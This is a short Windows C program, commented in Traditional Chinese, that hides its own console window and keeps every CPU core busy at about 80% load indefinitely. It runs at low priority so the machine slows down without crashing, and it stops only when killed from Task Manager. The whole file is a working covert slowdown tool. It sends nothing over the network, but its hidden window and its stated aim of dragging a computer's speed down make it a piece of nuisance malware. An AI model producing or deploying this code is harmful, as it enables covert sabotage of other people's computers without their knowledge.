#include <windows.h>
#include <stdio.h>

// 固定讓 CPU 維持在 80% 的負載（會變很慢但不會死機）
volatile int target_cpu_usage = 80;

DWORD WINAPI variable_cpu_burner(LPVOID lpParam) {
    LARGE_INTEGER frequency, start_time, end_time;
    QueryPerformanceFrequency(&frequency);
    double period_ticks = (frequency.QuadPart * 10.0) / 1000.0; 

    while (1) {
        int current_ratio = target_cpu_usage;
        double work_ticks = period_ticks * (current_ratio / 100.0);
        DWORD sleep_ms = (DWORD)(10 * (100 - current_ratio) / 100);

        QueryPerformanceCounter(&start_time);
        while (1) {
            QueryPerformanceCounter(&end_time);
            if ((end_time.QuadPart - start_time.QuadPart) >= work_ticks) {
                break; 
            }
        }
        if (sleep_ms > 0) Sleep(sleep_ms);
    }
    return 0;
}

int main() {
    // 【黑科技】這行能直接隱藏正在執行的 CMD/PowerShell 視窗，變成完全隱形
    ShowWindow(GetConsoleWindow(), SW_HIDE);

    // 讓這支程式以最低優先權跑，避免電腦熱當，只單純拖慢速度
    SetPriorityClass(GetCurrentProcess(), IDLE_PRIORITY_CLASS);

    SYSTEM_INFO sysInfo;
    GetSystemInfo(&sysInfo);
    int num_cores = sysInfo.dwNumberOfProcessors;

    HANDLE *threads = (HANDLE*)malloc(sizeof(HANDLE) * num_cores);
    for (int i = 0; i < num_cores; i++) {
        threads[i] = CreateThread(NULL, 0, variable_cpu_burner, NULL, 0, NULL);
        SetThreadPriority(threads[i], THREAD_PRIORITY_BELOW_NORMAL);
    }

    // 讓主程式在背景無限循環，直到從工作管理員關閉
    while (1) {
        Sleep(5000);
    }
    return 0;
}
